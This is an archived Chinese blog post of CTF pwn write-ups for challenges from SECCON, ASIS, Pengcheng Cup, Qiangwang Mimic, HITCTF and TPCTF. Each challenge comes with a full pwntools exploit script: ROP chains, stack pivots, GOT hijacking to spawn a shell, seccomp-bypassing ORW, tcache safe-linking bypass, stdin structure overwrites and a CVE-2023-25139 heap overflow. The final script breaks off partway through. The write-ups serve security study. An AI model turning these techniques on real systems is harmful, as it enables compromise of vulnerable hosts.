---
title: 赛题录
author: ixout
blog_name: ixout's blog
blog_url: https://ixout.github.io/
source_url: https://ixout.github.io/posts/26406
published_at: '2023-09-16'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- 学习记录
- 题解
- wp
summary: 最近比赛中遇到的题
license: 版权归原作者所有
content_hash: sha256:2e93e98489cc939545ea1afc83c1aa3e1f94acca3a2a152d8e5089a118963642
---

> **原文标题**：赛题录
> **作者 / 博客**：ixout（[ixout's blog](https://ixout.github.io/)）
> **原文链接**：<https://ixout.github.io/posts/26406>
> **发布日期**：2023-09-16 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 2023seccon-rop-2.35

**标签:栈溢出|栈迁移|got劫持|rop**

**题目介绍:**The number of ROP gadgets is declining worldwide.

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  system("echo Enter something:");
  return gets();
}
```

程序就两行代码

汇编

```
.text:0000000000401156
.text:0000000000401156                               ; int __cdecl main(int argc, const char **argv, const char **envp)
.text:0000000000401156                               public main
.text:0000000000401156                               main proc near                          ; DATA XREF: _start+18↑o
.text:0000000000401156
.text:0000000000401156                               var_10= byte ptr -10h
.text:0000000000401156
.text:0000000000401156                               ; __unwind {
.text:0000000000401156 F3 0F 1E FA                   endbr64
.text:000000000040115A 55                            push    rbp
.text:000000000040115B 48 89 E5                      mov     rbp, rsp
.text:000000000040115E 48 83 EC 10                   sub     rsp, 10h
.text:0000000000401162 48 8D 05 9B 0E 00 00          lea     rax, command                    ; "echo Enter something:"
.text:0000000000401169 48 89 C7                      mov     rdi, rax                        ; command
.text:000000000040116C E8 DF FE FF FF                call    _system
.text:000000000040116C
.text:0000000000401171 48 8D 45 F0                   lea     rax, [rbp+var_10]
.text:0000000000401175 48 89 C7                      mov     rdi, rax
.text:0000000000401178 B8 00 00 00 00                mov     eax, 0
.text:000000000040117D E8 DE FE FF FF                call    _gets
.text:000000000040117D
.text:0000000000401182 90                            nop
.text:0000000000401183 C9                            leave
.text:0000000000401184 C3                            retn
.text:0000000000401184                               ; } // starts at 401156
.text:0000000000401184
.text:0000000000401184                               main endp
.text:0000000000401184
.text:0000000000401184                               _text ends
.text:0000000000401184
```

checksec

```
[*] '/home/aichch/pwn/chall'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x3fe000)
```

保护基本不用考虑

常规思路自然是泄露libc等

不过这题程序没有单独使用过输出函数

唯一一次输出使用system实现的

因此根本无法做到泄露

---

第一次错误想法:

如下,可以发现gets的参数是由rbp确定的(rbp-0x10)

```
.text:0000000000401171 48 8D 45 F0                   lea     rax, [rbp+var_10]
.text:0000000000401175 48 89 C7                      mov     rdi, rax
.text:0000000000401178 B8 00 00 00 00                mov     eax, 0
.text:000000000040117D E8 DE FE FF FF                call    _gets
```

那么修改rbp就可以做到任意写了

看到以下这段代码,升起了

```
.text:0000000000401162 48 8D 05 9B 0E 00 00          lea     rax, command                    ; "echo Enter something:"
.text:0000000000401169 48 89 C7                      mov     rdi, rax                        ; command
.text:000000000040116C E8 DF FE FF FF                call    _system
.text:000000000040116C
```

修改command处字符串为/bin/sh

之后再rop到代码中执行system处

并在此之前做栈迁移,防止system栈越界

不过这个想法直接胎死腹中了

因为command所在段根本没有写权限

---

第二个思路:

同样是利用gets参数由rbp确定的

可以看到gets参数可控,system参数不可控

但如果把**gets函数劫持为system**

那就可以**执行可控参数的system函数**了

具体实施:

首先栈溢出让程序再次执行以一次gets(返回时leave已经修改rbp为可写gets的got表处)

这样在第二次gets的时候修改gets的got表为

system@plt+binsh字符串+目标rbp+lr+填充padding+binsh地址+0x10+0x401171

为了让system栈不越界还得再次栈迁移将栈往高处迁移

并将rbp控制位为-0x10刚好为binsh字符串

这样返回执行以下代码时

```
.text:0000000000401171 48 8D 45 F0                   lea     rax, [rbp+var_10]
.text:0000000000401175 48 89 C7                      mov     rdi, rax
.text:0000000000401178 B8 00 00 00 00                mov     eax, 0
.text:000000000040117D E8 DE FE FF FF                call    _gets
```

实际上执行的就是system(‘/bin/sh’)

**exp:**

```py
from pwn import*
p=process('./chall')
#p=remote('rop-2-35.seccon.games',9999)
elf=ELF('./chall')
gdb.attach(p,'b system')
pause()
rbp1=0x404030
pr=0x40113d
gets=0x401171
lr=0x401183
p.recv()
p.sendline(b'a'*16+p64(rbp1)+p64(gets))
p.sendline(p64(elf.plt['system'])+b'/bin/sh\x00'+p64(0x404800)+p64(lr)+b'\x00'*0x7c0+p64(0x404038)+p64(gets))
p.interactive()
```

## 其它题解

赛后发现这个题解更简单暴力

利用了main函数在返回时rdi是一个可写的地址(这就要去观察了,光理论分析要分析出有点难度)

于是在返回时直接调用gets@plt

然后又利用gets的返回值就是指向输入字符串的指针

```
.text:0000000000401169 48 89 C7                      mov     rdi, rax                        ; command
.text:000000000040116C E8 DF FE FF FF                call    _system
.text:000000000040116C
```

再加上面的gadget

就可以直接利用了

```py
#!/usr/bin/env python3
from pwn import *
context.update(arch='amd64', os='linux')
p, u = pack, unpack

r = remote('rop-2-35.seccon.games', 9999)

gets = 0x401060
ret = 0x401110
mov_rdi_rax_call_system = 0x401169

payload = b'A' * 0x18
payload += p64(gets)
payload += p64(ret)
payload += p64(mov_rdi_rax_call_system)
r.sendline(payload)

r.sendline('//////////////////bin/sh')

r.interactive(prompt='')
```

至于为什么要这么多`/`,不是很清楚但能观察到输入的字符串前面的某一个字符会变成其`ascii-1`对应的字符,例如`/`变为`.`,如果直接填`/bin/sh\x00`会变为`/bim/sh\x00`

# ASIS2023-hipwn

**标签:栈溢出|ret2libc|rop**

**题目介绍:**can you pwn??

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  char nbytes[72]; // [rsp+Ch] [rbp-54h] BYREF
  unsigned __int64 v5; // [rsp+58h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  setbuf(_bss_start, 0LL);
  setbuf(stdin, 0LL);
  while ( 1 )
  {
    puts("How much???");
    __isoc99_scanf("%u", nbytes);
    puts("ok... now send content");
    read(0, &nbytes[4], *(unsigned int *)nbytes);
    nbytes[*(unsigned int *)nbytes + 4] = 0;
    puts(&nbytes[4]);
    puts("wanna do it again?");
    __isoc99_scanf("%u", nbytes);
    if ( *(_DWORD *)nbytes != 0x539 )
      break;
    puts("i knew it");
  }
  return 0;
}
```

checksec,保护全开

```
[*] '/home/aichch/pwn/chall'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
```

很常规的一道**ret2libc**题,但踩了不少坑

实现如下:

1. 泄露canary
2. 泄露程序加载基址
3. 泄露libc
4. rop

观察一下栈

![](./images/01.webp)

利用main泄露程序加载基址

利用libc_start_main泄露libc

常规处理,没有什么特殊的

最后所有流程都完成但运行无法正常getshell,猜测是栈不对齐,加一个ret即可

**exp:**只适配了远程,但大致是这么个流程

```py
from pwn import*
context.log_level='debug'
#from LibcSearcher import*
elf=ELF('./chall')
prdi=0x2a3e5
p=process('./chall')
#p=remote('45.153.243.57',1337)
p.recv()
#gdb.attach(p)
#pause()
p.sendline(b'1024')
p.sendline(b'a'*0x48)
p.recvuntil(b'a'*0x48)
canary=u64(p.recv(8))-0xa
p.recv()
print(hex(canary))
p.sendline(b'1337')
p.sendline(b'1024')
p.send(b'a'*0x68)
p.recvuntil(b'a'*0x68)
code=u64(p.recv(6).ljust(8,b'\x00'))-0x11c9
puts_got=code+0x3fd0
print(hex(code))
p.sendline(b'1337')
p.sendline(b'1024')

p.send(b'a'*0xf8)
p.recvuntil(b'a'*0xf8)
libc_base=u64(p.recv(6).ljust(8,b'\x00'))-0x80-0x29dc0
p.recv()
print(hex(libc_base))
p.sendline(b'1337')
p.recv()
p.sendline(b'1024')
p.recv()
p.sendline(b'a'*0x48+p64(canary)+p64(0x1)+p64(libc_base+prdi)+p64(libc_base+0x1d8698)+p64(code+0x101a)+p64(libc_base+0x050d60))
p.recv()
p.recv()
p.sendline(b'133')
p.interactive()
#p.recv()
#p.recv()
#p.sendline(b'133')
#p.recvuntil(b'again?\n')
#p.recvuntil(b'again?\n')
#p.recv()
#puts_addr=u64(p.recv(6).ljust(8,b'\x00'))
#print(hex(puts_addr))
#libc=puts_addr-0x84ed0
#one=libc+0xeeccc
#p.sendline(b'1337')
#p.sendline(b'1024')
```

## 踩的坑

首先是程序没有给定libc版本,

然后我运行的环境是ubuntu20,gdb提示需要glibc_234

当时直接以为程序原本就是glibc234了,但实际上这是最小需求,真正可能libc版本更高

所以在泄露libc时,就出现了远程`__libc_start_main-125`并不能找到对应的libc的情况

即e40-7d=dc3无对应libc,当时压根没想到libc_start_main的函数偏移不同

脑子短路了一阵

之后利用更改rbp使得puts泄露got加以确定libc基址才回过神来

---

**小知识点:**

**libc中绝大部分函数地址是十六进制对齐,小部分是八进制对齐,极小部分是其他情况**

**因此当计算出的地址不是十六进制或八进制对齐基本可以认为是本地偏移与远程偏移有差**

**可以就近对齐十六进制或八进制尝试**

或者泄露其他函数对照

# 2023鹏城杯-silent

**标签:栈溢出|ret2text?|rop|栈迁移**

**题目介绍:**

程序十分简短

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  char buf[64]; // [rsp+10h] [rbp-40h] BYREF

  init_seccomp();
  alarm(0x1Eu);
  setvbuf(stdin, 0LL, 2, 0LL);
  setvbuf(stdout, 0LL, 2, 0LL);
  read(0, buf, 0x100uLL);
  return 0;
}
```

开启了沙盒

```
aichch@sword-shield:~/pwn$ seccomp-tools dump ./silent
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x00 0x06 0xc000003e  if (A != ARCH_X86_64) goto 0008
 0002: 0x20 0x00 0x00 0x00000000  A = sys_number
 0003: 0x35 0x00 0x01 0x40000000  if (A < 0x40000000) goto 0005
 0004: 0x15 0x00 0x03 0xffffffff  if (A != 0xffffffff) goto 0008
 0005: 0x15 0x02 0x00 0x0000003b  if (A == execve) goto 0008
 0006: 0x15 0x01 0x00 0x00000142  if (A == execveat) goto 0008
 0007: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0008: 0x06 0x00 0x00 0x00000000  return KILL
```

禁止execve,只能orw了

checksec

```
[*] '/home/aichch/pwn/silent'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x3fe000)
```

如果不是FULL RELRO可以考虑ret2dl

只能另作他解了

### 解1:

解1是比赛时根据找到的一题非常像的题目的思路做的

简单来说就是栈迁移将栈迁移到bss段,然后调用_*libc_start_main去启动一段代码,于是\*_libc_start_main会在迁移后的栈上留下read+17的代码地址,在read等系统调用级的代码中一般都会有syscall

如下所示

![](./images/02.webp)

不过如果用telescope这些查看的方式是找不到syscall的

![](https://cdn.jsdelivr.net/gh/ixout/ixout.github.io@main/img/2023-11-04_222054.png)

还是得用disassemble或者x去查看查找

![](./images/03.webp)

可以找到这一段,可以视为syscall;ret

![](./images/04.webp)

利用rop流将存储在栈中的read+17改为read+15便可以了

原理如上

实际利用过程中,选择采取重启read@plt表,毕竟其也属于代码段,而且刚好能更方便的利用__libc_start_main的参数

然后在libc_start_main启动read的时候把libc_start_main的返回栈修改为rop流接着进行orw

**exp:**

```py
from pwn import*

p=process('./silent')
#p=remote('172.10.0.8',9999)
elf=ELF('./silent')

def debug():
	gdb.attach(p,'b __libc_start_main')
	pause()

def csu(r12,r13,r14,r15):
    pay = p64(0x40095A)
    pay += p64(0) #rbx
    pay += p64(1) #rbp
    pay += p64(r12) #call_func
    pay += p64(r13) #edi
    pay += p64(r14) #rsi
    pay += p64(r15) #rdx
    pay += p64(0x400940)
    pay += b'\x00'*0x38
    return pay

#debug()
read_got = elf.got['read']
read_plt = elf.plt['read']
bss = 0x601100
leave_ret = 0x4008FC
pop_rbp = 0x400788
ret=0x4008FD
pay = b'a'*0x48 + csu(read_got,0,bss+0x400,0x580)
pay += p64(pop_rbp) + p64(bss+0x4f8) + p64(leave_ret)
p.send(pay)

syscall = 0x601560

payload = b'flag\x00\x00\x00\x00'+b"\x00"*0xf0+p64(bss+0x400)
payload +=csu(elf.got['__libc_start_main'],read_plt,0,bss+0x478)
p.send(payload)

payload=csu(read_got,0,syscall,1)+csu(read_got,0,bss+0x700,0x2)+ csu(syscall,bss+0x400,0,0)
payload+=csu(read_got,3,bss+0x420,80)+csu(read_got,0,bss+0x700,1)+csu(syscall,1,bss+0x420,40)#orw
p.send(payload)
pause()
p.send(b'\x2f')
pause()
p.send(b'22')
pause()
p.send(b'1')
pause()
p.interactive()
```

不过这种办法只能本地打通,远程似乎因为不是正常退出没有回显,又或者是flag的地址没有设对

### 解2:

赛后其他人的解法

用到了一个之前完全没听说过的magic gadget来使得stdout改写为libc中gadget syscall;ret;

学到了,不过得有`__do_global_dtors_aux`这个函数才行

这个magic gadget可能有好几种格式, 不过都在`__do_global_dtors_aux`中

**1**

```
0:  01 5d c3                add    DWORD PTR [rbp-0x3d],ebx
3:  0f 1f 44 00 00          nop    DWORD PTR [rax+rax*1+0x0]
8:  f3 c3                   repz ret
```

**2**

```
0:  01 5d c3                add    DWORD PTR [rbp-0x3d],ebx
3:  90                      nop
4:  c3                      ret
```

然后利用libc_csu_init和read的返回数控制前三个参数和rax的值

```py
from pwn import*
context(arch='amd64', os='linux',log_level="debug")
libc = ELF("/home/aichch/glibc-all-in-one/libs/2.27-3ubuntu1.6_amd64/libc-2.27.so")

def get_p(name):
    global p,elf
    # p = process(name,env={"LD_PRELOAD":"./libc-2.27.so"})
    p = remote("172.10.0.8",9999)
    elf = ELF(name)

pop_rdi = 0x0000000000400963
start = 0x400720
csu_1 = 0x00000000040095A
'''
mov     rdx, r15
mov     rsi, r14
mov     edi, r13d
call    ds:(__frame_dummy_init_array_entry - 600D90h)[r12+rbx*8]
add     rbx, 1
cmp     rbp, rbx
'''
csu_2 = 0x000000000400940
'''
pop     rbx
pop     rbp
pop     r12
pop     r13
pop     r14
pop     r15
retn
'''

get_p("./silent")
bss = 0x602100
magic = 0x00000000004007e8
leave_ret = 0x0000000000400876
stdout = 0x000000000601020
op = 0xffffffffffffffff & (0x00000000000d2625-libc.sym['_IO_2_1_stdout_'])
syscall = p64(csu_1) + p64(op) + p64(stdout+0x3d) + p64(1) + p64(0) + p64(0) + p64(0) + p64(magic)
payload = b"A"*0x48 + p64(csu_1) + p64(0) + p64(1) + p64(elf.got['read']) + p64(0) + p64(bss-8) + p64(0x200) + p64(csu_2)
payload += p64(bss-8)*3 + p64(0)*4 + p64(leave_ret)

p.send(payload)

sleep(0.2)

payload = b"/flag\x00\x00\x00" + syscall

payload += p64(csu_1) + p64(0) + p64(1) + p64(elf.got['read']) + p64(0) + p64(bss+0x300) + p64(0x200) + p64(csu_2)
payload += p64(0) + p64(0) + p64(1) + p64(stdout) + p64(bss-8) + p64(0) + p64(0) + p64(csu_2)
payload += p64(0)*2 + p64(1) + p64(elf.got['read']) + p64(3) + p64(bss+0x400) + p64(0x200) + p64(csu_2)
payload += p64(0)*2 + p64(1) + p64(elf.got['read']) + p64(0) + p64(bss+0x300) + p64(0x200) + p64(csu_2)
payload += p64(0)*2 + p64(1) + p64(stdout) + p64(1) + p64(bss+0x400) + p64(0x40) + p64(csu_2)

p.send(payload)
sleep(0.2)

p.send("\x00"*2)
sleep(0.2)
# gdb.attach(p,"")
# sleep(2)
p.send("\x00")
p.interactive()
```

只能说不愧是大佬,见多识广有经验

# 2023第六届强网拟态- noob_heap

**标签:off-by-null|malloc_consolidate|rop|栈迁移|unlink|tcache attack**

**题目介绍:**noob_heap

checksec

```
Arch:     amd64-64-little
RELRO:    Full RELRO
Stack:    Canary found
NX:       NX enabled
PIE:      PIE enabled
```

保护全开,还有沙盒,禁掉了execve,目标是orw

glibc是2.35,算是高版本了

程序实现就是老四样:增删查改

其中edit存在off by null

让人比较难受的一个点是malloc申请的size只能处于0x20到0x80

这也就是说chunk正常情况下是不会被放到unsorted中的,而2.32往上的版本的fastbin和tcachebin都是加密过的,也就是说无法泄露堆和libc

这里就需要用到一个知识点:

**scanf读取数字时发送一个非常长的数字字符串会触发malloc和free**,申请的chunk大小为0x810处于largebin,会触发malloc_consolidate处理fastbin

那么最终流程如下:

1. 申请足够的chunk,并释放使其有足够的数量被放入fastbin,这里申请时就要为之后的fake chunk做一些铺垫,提前写上一些东西
2. 利用sacnf触发malloc_consolidate,使fastbin合并并加入smallbin称为C0
3. 申请chunk泄露libc和heap
4. 从合并后的chunk中切出一部分C1,off by null覆盖掉剩余部分的size
5. free C1前面的chunk,使得C1进行unlink,并最终造成堆块堆叠
6. 再将堆叠后的chunk的C1部分取出作为C2,现在可以uaf进行tcache攻击了
7. tache attack取出environ符号,获得栈地址
8. 再tcache attack取出返回栈,进行rop构造,因为可写栈有限,所以可以栈迁移到堆上,之后无论是再次栈迁移,还是利用setcontext都可行

**exp:**

```py
from pwn import*

elf_path='./nb'

libc=ELF('./libc.so.6')
#p=remote("pwn-9c590524c0.challenge.xctf.org.cn", 9999, ssl=True)
p=process(elf_path)
elf=ELF(elf_path)
context.binary=elf_path

context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(cintent)
itr =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def menu(cho):
	sla(b'Chioce >> ',tbs(cho))

def add(size):
	menu(1)
	sla(b'Size: ',tbs(size))

def edit(idx,content):
	menu(3)
	sla(b'Index: ',tbs(idx))
	sa(b'Note: ',content)

def delete(idx):
	menu(2)
	sla(b'Index: ',tbs(idx))

def show(idx):
	menu(4)
	sla(b'Index: ',tbs(idx))

def debug():
	gdb.attach(p)
	pause()

for i in range(0x10):
	add(0x78)
	edit(i,(p64(0x100)+p64(0x20))*7)

for i in range(7):
	delete(0xf-i)

for i in range(4):
	delete(0xf-7-i)

debug()
sl(b'1'*0x400)

add(0x38)

show(5)
#debug()
libc.address=u64(r(6).ljust(8,b'\x00'))-0x219CE0-0x1f0#

leak('libc',libc.address)

edit(5,b'a'*0x38)

delete(0)
delete(3)
sl(b'1'*0x500)

for i in range(9):
	add(0x78)

show(12)

heap=u64(r(5).rjust(6,b'\x00').ljust(8,b'\x00'))*16
leak('heap',heap)

delete(12)
delete(11)
delete(10)
delete(9)
delete(8)
delete(7)
delete(6)

edit(5,p64(heap+0x510)+p64(heap+0x510)+p64(0)*4+p64(0x40))

delete(4)

sl(b'1'*0x500)

add(0x38)
add(0x38)
add(0x38)
add(0x38)
delete(4)
delete(6)
delete(8)
delete(5)

environ=libc.sym['__environ']
leak('environ',environ)
edit(7,p64(environ^(heap>>12)))

add(0x38)
add(0x38)
show(5)
stack=u64(r(6).ljust(8,b'\x00'))-0x130
leak('stack',stack)

delete(4)
edit(7,p64((stack-0x18)^(heap>>12)))

add(0x38)

add(0x38)

add(0x78)
add(0x78)
nnn=heap+0x8a0
mmm=heap+0x820
edit(7,b'/flag\x00')

edit(9,p64(mmm-8)+p64(libc.address+0x2a3e5)+p64(heap+0x520)+p64(libc.address+0x45eb0)+p64(2)+p64(libc.address+0x796a2)+p64(0)+p64(libc.address+0x1214ee)+p64(0)+p64(libc.address+0x91316)+p64(libc.address+0x2a3e5)+p64(3)+p64(libc.address+0x4da83))

payload=p64(libc.address+0x1214ee)
payload+=p64(heap+0x530)+p64(libc.address+0x796a2)+p64(0x100)+p64(libc.address+0x45eb0)+p64(0)+p64(libc.address+0x91316)
payload+=p64(libc.address+0x2a3e5)+p64(1)+p64(libc.address+0x1214ee)
payload+=p64(heap+0x530)+p64(libc.address+0x45eb0)+p64(1)+p64(libc.address+0x91316)
edit(8,payload)

#edit(6,p64(heap)+p64(libc.address+0x2a3e5)+p64(0)+p64(libc.address+0x2be51)+p64(heap)+p64(libc.sym['read'])+p64(libc.address+0x562ec))

edit(6,p64(0)*2+p64(nnn)+p64(libc.address+0x4da83))

itr()
```

**需要注意的几个点:**

1. 可以看到开始申请chunk的时候,`edit(i,(p64(0x100)+p64(0x20))*7)`往堆里填充p64(0x100)+p64(0x20),这就是未之后的off-by-null做准备,C0的size被写为0x100时,往后找到的chunk就会以写入的p64(0x100)+p64(0x20)作为prev_size和size,保持堆不被破坏,并且绕过许多物理相邻chunk检查
2. orw时,open的参数大多数时候可以只顾第一个参数也就是文件名指针,那可能是因为遗留的第二三个指针的值恰好合适,这次遇到了一个问题,open无法正确打开文件,因此还需要清空其第二三个参数,不过远程打通了,本地通不了(read永远读入0个字符)
3. 这里exp泄露heap地址时其实可以与上一步合并一起利用,exp里其实多做了一些步骤,具体做法是再释放两个不相邻的chunk,之后接连取出,泄露bk字段
4. 2.32及以上fastbin和tcache进行了加密,所以进行tcache攻击时需要先处理目标地址

## 关于tcache和fast加密后的heap leak

在2.32版本中加入了关于tcache和fast的加密

```c
static __always_inline void
tcache_put (mchunkptr chunk, size_t tc_idx)
{
  tcache_entry *e = (tcache_entry *) chunk2mem (chunk);

  /* Mark this chunk as "in the tcache" so the test in _int_free will
     detect a double free.  */
  e->key = tcache_key;

  e->next = PROTECT_PTR (&e->next, tcache->entries[tc_idx]);
  tcache->entries[tc_idx] = e;
  ++(tcache->counts[tc_idx]);
}

/* Caller must ensure that we know tc_idx is valid and there's
   available chunks to remove.  */
static __always_inline void *
tcache_get (size_t tc_idx)
{
  tcache_entry *e = tcache->entries[tc_idx];
  if (__glibc_unlikely (!aligned_OK (e)))
    malloc_printerr ("malloc(): unaligned tcache chunk detected");
  tcache->entries[tc_idx] = REVEAL_PTR (e->next);
  --(tcache->counts[tc_idx]);
  e->key = 0;
  return (void *) e;
}
```

不过这个加密十分简单

```c
#define PROTECT_PTR(pos, ptr) \
  ((__typeof (ptr)) ((((size_t) pos) >> 12) ^ ((size_t) ptr)))
#define REVEAL_PTR(ptr)  PROTECT_PTR (&ptr, ptr)
```

现在无法像以往那样直接泄露heap

如果某个chunk并不是第一个放入处于空状态的tcache的chunk,那么就无法泄露heap

不过如果这个chunk是第一个放入处于空状态的tcache,那么因为tcache->counts[tc_idx]在tcache为空时默认为0,也就是说该chunk的next字段是由其next字段地址右移12位与0异或得到的,也就是next字段地址右移12位,再结合heap页对齐,便能够泄露heap了

# 2023hitctf-scanf

**标签:scanf利用|stdin利用|堆**

**题目介绍:**

程序提供了两个申请chunk的接口,每次malloc后会立即要求向其中scanf一个数字

```c
if ( v0 == '{' )
{
  qword_4060 = malloc(0x20uLL);
  __isoc99_scanf("%ld", qword_4060);
}
if ( v0 == '[' )
  {
      ptr = malloc(0x10uLL);
      __isoc99_scanf("%d", ptr);
   }
```

以及对应的free,在free前会将fd字段作为一个数字输出

```c
if ( qword_4060 )
{
  printf("%ld\n", *(_QWORD *)qword_4060);
  free(qword_4060);
  qword_4060 = 0LL;
}
    if ( ptr )
    {
      printf("%d\n", *(unsigned int *)ptr);
      free(ptr);
      ptr = 0LL;
    }
```

此外还提供了一次单字节置零的机会,以及一个getchar接口

```c
if ( !qword_4078 )
{
  read(0, &qword_4078, 8uLL);
  *(_BYTE *)qword_4078 = 0;
}

if ( v0 == '(' )
{
  byte_4068 = getchar();
}
```

---

因为处于free的chunk最多只能有两个,且没有足够的操作接口,使得我们无法利用常规的方案

不过无论如何,必做的都是泄露libc

此处我们可以利用scanf读取大数字时触发malloc_consolidate

使得释放的chunk被放入smallbin从而在fd字段写上libc

但是malloc后程序强制我们向fd字段scanf,而scanf又会改变其中的libc,这时候可以用到scanf读数字绕过,即发送`+-.`三个字符中任意一个

成功泄露libc后,接下来又该如何利用

考虑到程序提供的单字节置零还没使用,于是有可以利用stdin任意写

通过单字节置零将stdin结构体的_IO_buf_base的最低字节置零,使其指向自身

在此之前先将`/bin/sh\0`字符串解包以十进制数发送以获得字符串

然后置零

观察stdin结构体

```
0x7f904eccb8e0 <_IO_2_1_stdin_>:	0x00000000fbad208b	0x00007f904eccb963
0x7f904eccb8f0 <_IO_2_1_stdin_+16>:	0x00007f904eccb964	0x00007f904eccb963
0x7f904eccb900 <_IO_2_1_stdin_+32>:	0x00007f904eccb963	0x00007f904eccb963
0x7f904eccb910 <_IO_2_1_stdin_+48>:	0x00007f904eccb963	0x00007f904eccb963
0x7f904eccb920 <_IO_2_1_stdin_+64>:	0x00007f904eccb964	0x0000000000000000
```

_IO_buf_base的最低字节置零的话,要填充3个字段才能再次到_IO_buf_base字段

将_IO_buf_base设为free_hook的地址,_IO_buf_base改为free_hook+8

然后此时_IO_read_ptr!=_IO_read_end

读取了0x28个字符,虽然是scanf读的但因为第一个字符为非数字字符所以直接接跳过了,所以不需要换行

所以需要使用getchar*0x28次

然后再读取就能改写free_hook了

**exp:**

```py
from pwn import *

def dbg():
	gdb.attach(io)
	pause()

context.log_level='debug'

io=process('./pwn')
libc = ELF('/home/aichch/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so')

io.sendline(b'{}[{}]{*[]' + b'(' * 0x28 + b'[}')
io.sendline(b'0')
io.recvline()
io.sendline(b'9' * 0x400)
io.sendline(b'+')
libc_base = int(io.recvline(keepends=False)) - 0x3c4b98
free_hook_addr = libc_base + 0x3c67a8
stdin_addr = libc_base + libc.sym['_IO_2_1_stdin_']
stdin_buf_base_addr = stdin_addr + 0x8 * 7
system_addr = libc_base + libc.sym['system']

success('libc_base: %x', libc_base)
success('stdin: %x', stdin_addr)

io.recvline()
io.sendline(str(u64(b'/bin/sh\0')).encode())
#dbg()
io.send(p64(stdin_buf_base_addr))

io.send(p64(stdin_addr + 0x83) * 3 + p64(free_hook_addr) + p64(free_hook_addr +
0x8))
#pause()
io.recvline()
#for i in range(0x28):
#	io.send(b'')
#sleep(1)
io.send(p64(system_addr))
io.interactive()
```

# 2023tpctf-safehttpd

**标签:CVE-2023-25139|堆**

**题目介绍:**

这题可以说一半的难度来自于逆向,逆向的量比较大,要搞清楚程序在做什么要花不少时间

不过只要足够的耐心,按照理解一个个将变量与函数命名,总能搞懂的

此外还用到了一个setlocale函数的cve,具体介绍在下方

这道题的第一大难点就是完成与程序交互的脚本

也就是上面说的逆向,完成了这一步

程序对每一个用户都会分配一个管理chunk(内部蕴含一个用来写的指针)

接下来就是利用CVE-2023-25139造成的缓冲区溢出使得一个管理chunk的写指针指向另一个管理指针,进而控制其写指针

并辅以利用程序判断用户时利用**‘:’**切割,使得原本只能由root使用的show和note功能可以被使用

构造时注意setlocale函数会产生大量的堆利用痕迹

那么此时已经可以做到任意地址任意写了

到这里,之后的利用就十分轻易了

可以采用泄露`__environ`符号,修改返回地址进行rop攻击与之前的强网拟态noo_heap大致相同

当然若是要采用io流攻击也是可以的

```py
from pwn import *

def debug(c = 0):
    if(c):
        gdb.attach(p, c)
    else:
        gdb.attach(p)
        pause()
def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
#-----------------------------------------------------------------------------------------
s = lambda data : p.send(data)
sa  = lambda text,data  :p.sendafter(text, data)
sl  = lambda data   :p.sendline(data)
sla = lambda text,data  :p.sendlineafter(text, data)
r   = lambda num=4096   :p.recv(num)
rl  = lambda text   :p.recvuntil(text)
pr = lambda num=4096 :print(p.recv(num))
inter   = lambda        :p.interactive()
l32 = lambda    :u32(p.recvuntil(b'\xf7')[-4:].ljust(4,b'\x00'))
l64 = lambda    :u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
uu32    = lambda    :u32(p.recv(4).ljust(4,b'\x00'))
uu64    = lambda    :u64(p.recv(6).ljust(8,b'\x00'))
int16   = lambda data   :int(data,16)
lg= lambda s, num   :p.success('%s -> 0x%x' % (s, num))
#-----------------------------------------------------------------------------------------

context(os='linux', arch='amd64', log_level='debug')
#p = remote('122.9.149.82', 9999)
p = process('./httpd')
elf = ELF('./httpd')
libc = ELF('./libc.so.6')

def init(fd):
    pl = 'GET /init\nStdout: ' + str(fd) + '\n'
    sl(pl)
    rand = process('get_rand')
    value = rand.recv(13)
    rand.close()
    return value

def setlocal(data, fd):
    pl = 'GET /setlocale?' + data + '\nStdout: ' + str(fd) + '\n'
    sl(pl)
def reg(name, pawd, uid, size, fd):
    pl = 'GET /register?' + 'username=' + name + '&password=' + pawd + '&uid=' + str(uid) + '&len=' + str(size) + '\nStdout: ' + str(fd) + '\n'
    sl(pl)
def test(data):
    pl = 'GET /test' + data + '\n'
    sl(pl)
def logoff(name, pawd, fd):
    pl = 'GET /logoff?' + 'username=' + name + '&password=' + pawd + '\nStdout: ' + str(fd) + '\n'
    sl(pl)
def show(name, pawd, fd):
    pl = 'GET /show?' + 'username=' + name + '&password=' + pawd + '\nStdout: ' + str(fd) + '\n'
    sl(pl)
def edit(name, pawd, size, data, fd):
    pl = b'POST /note?' + b'username=' + name + b'&password=' + pawd + b'\nContent-Length: ' + str(size).encode() + b'\nStdout: ' + str(fd).encode() + b'\n'
    sl(pl)
    sleep(1)
    s(data)
def exit_():
    pl = 'GET /poweroff\n'
    sl(pl)

pas1 = init(3)
logoff('root', pas1.decode(), 3)#放入unsorted以此泄露
pas1 = init(3)
show('root', pas1.decode(), 1)
libc_base = l64() - 0x1f6ce0

reg('b', 'b', 0x3e8, 0x50, 3)
reg('c', 'b', 0x3e8, 0x50, 3)
logoff('c', 'b', 3)

setlocal('=' + 'en_US.UTF-8', 3)
